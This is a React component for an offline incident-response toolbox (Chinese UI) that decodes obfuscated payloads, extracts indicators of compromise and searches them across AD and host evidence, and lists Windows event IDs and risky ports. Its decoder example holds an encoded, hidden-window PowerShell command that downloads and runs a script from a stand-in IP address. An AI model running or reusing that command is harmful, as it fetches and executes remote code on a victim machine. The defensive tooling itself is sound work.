import React, { useEffect, useMemo, useState } from 'react';
import {
  BookOpen,
  Check,
  Code2,
  Copy,
  Crosshair,
  Radar,
  Search,
  Sparkles,
  X,
} from 'lucide-react';
import type { ADSnapshot } from '../types/snapshot';
import type { HostTriageSnapshot } from '../types/triage';
import {
  AD_PORTS_CHEATSHEET,
  extractIOCs,
  huntAcrossAllEvidence,
  smartDecodePayload,
  WINDOWS_EVENT_CHEATSHEET,
} from '../engine/irUtils';

export type ToolboxTab = 'decoder' | 'ioc' | 'cheatsheet';

interface IRToolboxDrawerProps {
  open: boolean;
  initialTab?: ToolboxTab;
  initialText?: string;
  adSnapshot: ADSnapshot | null;
  hosts: HostTriageSnapshot[];
  onClose: () => void;
}

export function IRToolboxDrawer({
  open,
  initialTab = 'decoder',
  initialText = '',
  adSnapshot,
  hosts,
  onClose,
}: IRToolboxDrawerProps) {
  const [tab, setTab] = useState<ToolboxTab>(initialTab);
  const [decodeInput, setDecodeInput] = useState('');
  const [iocInput, setIocInput] = useState('');
  const [huntQuery, setHuntQuery] = useState('');
  const [cheatQuery, setCheatQuery] = useState('');
  const [copiedId, setCopiedId] = useState<string | null>(null);

  useEffect(() => {
    if (!open) return;
    setTab(initialTab);
    if (initialText) {
      if (initialTab === 'decoder') setDecodeInput(initialText);
      if (initialTab === 'ioc') {
        setHuntQuery(initialText);
        if (!iocInput) setIocInput(initialText);
      }
    }
  }, [open, initialTab, initialText]);

  const decodedResults = useMemo(() => smartDecodePayload(decodeInput), [decodeInput]);
  const extracted = useMemo(() => extractIOCs(iocInput), [iocInput]);
  const huntHits = useMemo(
    () => huntAcrossAllEvidence(huntQuery, adSnapshot, hosts),
    [huntQuery, adSnapshot, hosts],
  );

  const filteredEvents = useMemo(() => {
    const q = cheatQuery.trim().toLowerCase();
    if (!q) return WINDOWS_EVENT_CHEATSHEET;
    return WINDOWS_EVENT_CHEATSHEET.filter((e) =>
      `${e.id} ${e.category} ${e.title} ${e.meaning}`.toLowerCase().includes(q),
    );
  }, [cheatQuery]);

  if (!open) return null;

  const copy = (id: string, val: string) => {
    navigator.clipboard?.writeText(val);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 1500);
  };

  return (
    <div
      className="fixed inset-0 z-50 flex justify-end backdrop-blur-[4px]"
      style={{ backgroundColor: 'rgba(0, 0, 0, 0.25)' }}
      onClick={onClose}
    >
      <div
        className="w-full max-w-[540px] h-full flex flex-col overflow-hidden"
        style={{
          backgroundColor: 'var(--bg-surface)',
          borderLeft: '1px solid var(--border-strong)',
          boxShadow: 'var(--shadow-elevated)',
        }}
        onClick={(e) => e.stopPropagation()}
      >
        {/* Header */}
        <div
          className="px-5 py-4 flex items-center justify-between"
          style={{
            backgroundColor: 'var(--bg-surface-alt)',
            borderBottom: '1px solid var(--border)',
          }}
        >
          <div className="flex items-center gap-3">
            <div
              className="w-9 h-9 rounded-xl flex items-center justify-center"
              style={{
                backgroundColor: 'var(--accent-soft)',
                color: 'var(--accent)',
              }}
            >
              <Sparkles className="w-4 h-4" />
            </div>
            <div>
              <h3 className="text-[15px] font-semibold" style={{ color: 'var(--text-primary)' }}>
                离线应急随身工具箱
              </h3>
              <p className="text-[11.5px]" style={{ color: 'var(--text-secondary)' }}>
                载荷解码 · IOC 跨证据反查 · 关键 Event ID / 端口速查
              </p>
            </div>
          </div>
          <button
            onClick={onClose}
            className="p-1.5 rounded-lg hover:bg-[var(--bg-hover)] cursor-pointer transition"
            style={{ color: 'var(--text-secondary)' }}
          >
            <X className="w-4 h-4" />
          </button>
        </div>

        {/* Apple Segmented Tabs */}
        <div
          className="px-5 py-3"
          style={{
            backgroundColor: 'var(--bg-surface)',
            borderBottom: '1px solid var(--border)',
          }}
        >
          <div className="apple-segmented w-full">
            {[
              { id: 'decoder', label: '智能载荷解码', icon: Code2 },
              { id: 'ioc', label: 'IOC 提取与反查', icon: Radar },
              { id: 'cheatsheet', label: '离线速查手册', icon: BookOpen },
            ].map((t) => {
              const Icon = t.icon;
              const active = tab === t.id;
              return (
                <button
                  key={t.id}
                  onClick={() => setTab(t.id as ToolboxTab)}
                  data-active={active}
                  className="apple-segmented-item flex-1 inline-flex items-center justify-center gap-1.5 py-1.5 px-2.5 text-[12px]"
                >
                  <Icon className="w-3.5 h-3.5" />
                  {t.label}
                </button>
              );
            })}
          </div>
        </div>

        {/* Body */}
        <div className="flex-1 overflow-y-auto p-5 space-y-4 text-[12.5px]">
          {tab === 'decoder' && (
            <>
              <div className="space-y-2">
                <div className="flex items-center justify-between">
                  <label className="font-semibold" style={{ color: 'var(--text-primary)' }}>
                    粘贴混淆命令 / Base64 / PowerShell -enc / Hex / URL
                  </label>
                  <button
                    onClick={() =>
                      setDecodeInput(
                        'powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwA6ADgAMAA4ADAALwB1AHAAZABhAHQAZQAuAHAAcwAxACcAKQA=',
                      )
                    }
                    className="text-[12px] font-medium hover:underline cursor-pointer"
                    style={{ color: 'var(--accent)' }}
                  >
                    填入示例
                  </button>
                </div>
                <textarea
                  rows={5}
                  value={decodeInput}
                  onChange={(e) => setDecodeInput(e.target.value)}
                  placeholder="直接粘贴整条 powershell.exe -enc ... 命令或编码字符串，将自动识别 UTF-16LE / UTF-8 / Gzip+Base64 / URL / Hex..."
                  className="apple-input w-full p-3 font-mono text-[12px]"
                />
              </div>

              {decodedResults.length === 0 ? (
                <div
                  className="p-6 rounded-2xl text-center text-[12.5px]"
                  style={{
                    backgroundColor: 'var(--bg-subtle)',
                    color: 'var(--text-tertiary)',
                  }}
                >
                  {decodeInput.trim()
                    ? '未识别到常见可解码载荷（支持 PowerShell -enc、Base64、Gzip+Base64、URL、Hex、\\uXXXX）。'
                    : '输入混淆载荷后自动实时解码。'}
                </div>
              ) : (
                <div className="space-y-3">
                  {decodedResults.map((res, idx) => {
                    const iocsInDecoded = extractIOCs(res.output);
                    const flatIps = [...iocsInDecoded.publicIps, ...iocsInDecoded.privateIps];
                    return (
                      <div
                        key={idx}
                        className="rounded-2xl p-4 space-y-2.5"
                        style={{
                          backgroundColor: 'var(--green-soft)',
                          border: '1px solid var(--green-border)',
                        }}
                      >
                        <div className="flex items-center justify-between">
                          <span className="font-semibold" style={{ color: 'var(--green)' }}>
                            {res.method}
                          </span>
                          <button
                            onClick={() => copy(`dec_${idx}`, res.output)}
                            className="apple-btn-secondary inline-flex items-center gap-1 px-2.5 py-1 text-[11.5px]"
                          >
                            {copiedId === `dec_${idx}` ? (
                              <Check className="w-3 h-3" style={{ color: 'var(--green)' }} />
                            ) : (
                              <Copy className="w-3 h-3" />
                            )}
                            复制结果
                          </button>
                        </div>
                        <pre
                          className="p-3 rounded-xl font-mono text-[12px] whitespace-pre-wrap break-all"
                          style={{
                            backgroundColor: 'var(--bg-surface)',
                            color: 'var(--text-primary)',
                            border: '1px solid var(--border)',
                          }}
                        >
                          {res.output}
                        </pre>
                        {flatIps.length > 0 && (
                          <div className="flex flex-wrap items-center gap-1.5 pt-1">
                            <span className="text-[11px]" style={{ color: 'var(--text-secondary)' }}>
                              发现 IP：
                            </span>
                            {flatIps.map((ip) => (
                              <button
                                key={ip}
                                onClick={() => {
                                  setHuntQuery(ip);
                                  setTab('ioc');
                                }}
                                className="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-full font-mono text-[11px] font-semibold cursor-pointer"
                                style={{
                                  backgroundColor: 'var(--red-soft)',
                                  color: 'var(--red)',
                                }}
                              >
                                <Crosshair className="w-3 h-3" />
                                跨证据反查 {ip}
                              </button>
                            ))}
                          </div>
                        )}
                      </div>
                    );
                  })}
                </div>
              )}
            </>
          )}

          {tab === 'ioc' && (
            <>
              <div
                className="rounded-2xl p-4 space-y-3"
                style={{
                  backgroundColor: 'var(--bg-surface-alt)',
                  border: '1px solid var(--accent-border)',
                }}
              >
                <div className="flex items-center justify-between">
                  <span
                    className="font-semibold flex items-center gap-1.5"
                    style={{ color: 'var(--accent)' }}
                  >
                    <Crosshair className="w-4 h-4" />
                    跨全部已导入证据全局反查
                  </span>
                  <span className="text-[11px]" style={{ color: 'var(--text-tertiary)' }}>
                    {adSnapshot ? `1 个 AD 域` : '无 AD'} · {hosts.length} 台主机
                  </span>
                </div>
                <div className="relative">
                  <Search
                    className="w-3.5 h-3.5 absolute left-3 top-1/2 -translate-y-1/2"
                    style={{ color: 'var(--text-tertiary)' }}
                  />
                  <input
                    type="text"
                    value={huntQuery}
                    onChange={(e) => setHuntQuery(e.target.value)}
                    placeholder="输入 IP / 账号 / 进程名 / 文件名 / 域名 (如 198.51.100.23)..."
                    className="apple-input w-full pl-8 pr-3 py-2 text-[12.5px]"
                  />
                </div>
                {huntQuery.trim() && (
                  <div className="space-y-2 max-h-60 overflow-y-auto">
                    <div className="text-[11.5px]" style={{ color: 'var(--text-secondary)' }}>
                      共命中 <strong style={{ color: 'var(--accent)' }}>{huntHits.length}</strong> 条跨源线索
                    </div>
                    {huntHits.length === 0 ? (
                      <div className="py-2" style={{ color: 'var(--text-tertiary)' }}>
                        当前已导入的 AD 快照与主机取证包中未命中该 IOC。
                      </div>
                    ) : (
                      huntHits.map((hit, i) => (
                        <div
                          key={i}
                          className="p-3 rounded-xl space-y-1"
                          style={{
                            backgroundColor: 'var(--bg-surface)',
                            border: '1px solid var(--border)',
                          }}
                        >
                          <div className="flex items-center justify-between gap-2">
                            <span
                              className="px-2 py-0.5 rounded-full text-[10.5px] font-semibold"
                              style={
                                hit.module === 'AD'
                                  ? {
                                      backgroundColor: 'var(--purple-soft)',
                                      color: 'var(--purple)',
                                    }
                                  : {
                                      backgroundColor: 'var(--accent-soft)',
                                      color: 'var(--accent)',
                                    }
                              }
                            >
                              {hit.source}
                            </span>
                            <span
                              className="text-[11px] truncate"
                              style={{ color: 'var(--text-secondary)' }}
                            >
                              {hit.location}
                            </span>
                          </div>
                          <div
                            className="font-mono text-[11.5px] break-all"
                            style={{ color: 'var(--text-primary)' }}
                          >
                            {hit.snippet}
                          </div>
                        </div>
                      ))
                    )}
                  </div>
                )}
              </div>

              <div className="space-y-2">
                <label className="font-semibold block" style={{ color: 'var(--text-primary)' }}>
                  批量文本 IOC 自动提取（支持自动还原 hxxp / [.] 脱敏）
                </label>
                <textarea
                  rows={4}
                  value={iocInput}
                  onChange={(e) => setIocInput(e.target.value)}
                  placeholder="粘贴任意杂乱告警、邮件、日志或威胁情报，自动提取去重公网 IP / 内网 IP / URL / 域名 / Hash..."
                  className="apple-input w-full p-3 font-mono text-[12px]"
                />
              </div>

              {iocInput.trim() && (
                <div className="space-y-3">
                  {[
                    { title: '公网 IP', list: extracted.publicIps, bg: 'var(--red-soft)', fg: 'var(--red)' },
                    { title: '内网 IP', list: extracted.privateIps, bg: 'var(--accent-soft)', fg: 'var(--accent)' },
                    { title: 'URL', list: extracted.urls, bg: 'var(--orange-soft)', fg: 'var(--orange)' },
                    { title: '域名', list: extracted.domains, bg: 'var(--amber-soft)', fg: 'var(--amber)' },
                    { title: '文件哈希', list: extracted.hashes, bg: 'var(--purple-soft)', fg: 'var(--purple)' },
                  ].map(
                    (grp) =>
                      grp.list.length > 0 && (
                        <div key={grp.title} className="space-y-1.5">
                          <div
                            className="flex items-center justify-between text-[12px]"
                            style={{ color: 'var(--text-secondary)' }}
                          >
                            <span>
                              {grp.title} ({grp.list.length})
                            </span>
                            <button
                              onClick={() => copy(grp.title, grp.list.join('\n'))}
                              className="font-medium hover:underline cursor-pointer"
                              style={{ color: 'var(--accent)' }}
                            >
                              {copiedId === grp.title ? '已复制' : '复制全部'}
                            </button>
                          </div>
                          <div className="flex flex-wrap gap-1.5">
                            {grp.list.map((val) => (
                              <button
                                key={val}
                                onClick={() => setHuntQuery(val)}
                                title="点击立即跨全部证据反查"
                                className="px-2.5 py-0.5 rounded-full font-mono text-[11px] font-medium cursor-pointer break-all text-left"
                                style={{ backgroundColor: grp.bg, color: grp.fg }}
                              >
                                {val}
                              </button>
                            ))}
                          </div>
                        </div>
                      ),
                  )}
                </div>
              )}
            </>
          )}

          {tab === 'cheatsheet' && (
            <div className="space-y-5">
              <div className="relative">
                <Search
                  className="w-3.5 h-3.5 absolute left-3 top-1/2 -translate-y-1/2"
                  style={{ color: 'var(--text-tertiary)' }}
                />
                <input
                  type="text"
                  value={cheatQuery}
                  onChange={(e) => setCheatQuery(e.target.value)}
                  placeholder="快速检索 Windows Event ID（如 4723 / 4725 / 1102 / DCSync）..."
                  className="apple-input w-full pl-8 pr-3 py-2 text-[12.5px]"
                />
              </div>

              <div className="space-y-2">
                <div className="font-semibold" style={{ color: 'var(--text-primary)' }}>
                  高频 Windows 安全事件 ID 速查
                </div>
                <div
                  className="divide-y divide-[var(--border-subtle)] rounded-2xl overflow-hidden"
                  style={{
                    backgroundColor: 'var(--bg-surface-alt)',
                    border: '1px solid var(--border)',
                  }}
                >
                  {filteredEvents.map((e) => (
                    <div key={e.id} className="p-3.5 space-y-1">
                      <div className="flex items-center gap-2 flex-wrap">
                        <span
                          className="font-mono font-bold px-2 py-0.5 rounded-full text-[11.5px]"
                          style={{
                            backgroundColor: 'var(--accent-soft)',
                            color: 'var(--accent)',
                          }}
                        >
                          {e.id}
                        </span>
                        <span
                          className="text-[10.5px] px-2 py-0.5 rounded-full"
                          style={{
                            backgroundColor: 'var(--bg-subtle)',
                            color: 'var(--text-secondary)',
                          }}
                        >
                          {e.category}
                        </span>
                        <span className="font-semibold" style={{ color: 'var(--text-primary)' }}>
                          {e.title}
                        </span>
                      </div>
                      <p className="leading-relaxed" style={{ color: 'var(--text-secondary)' }}>
                        {e.meaning}
                      </p>
                    </div>
                  ))}
                </div>
              </div>

              <div className="space-y-2">
                <div className="font-semibold" style={{ color: 'var(--text-primary)' }}>
                  域渗透与内网横向重点监控端口
                </div>
                <div
                  className="divide-y divide-[var(--border-subtle)] rounded-2xl overflow-hidden"
                  style={{
                    backgroundColor: 'var(--bg-surface-alt)',
                    border: '1px solid var(--border)',
                  }}
                >
                  {AD_PORTS_CHEATSHEET.map((p) => (
                    <div key={p.port} className="p-3.5 flex items-start justify-between gap-3">
                      <div className="shrink-0">
                        <div className="font-mono font-bold" style={{ color: 'var(--orange)' }}>
                          {p.port}
                        </div>
                        <div className="text-[10.5px]" style={{ color: 'var(--text-tertiary)' }}>
                          {p.proto}
                        </div>
                      </div>
                      <div
                        className="text-right leading-relaxed"
                        style={{ color: 'var(--text-secondary)' }}
                      >
                        {p.risk}
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
}
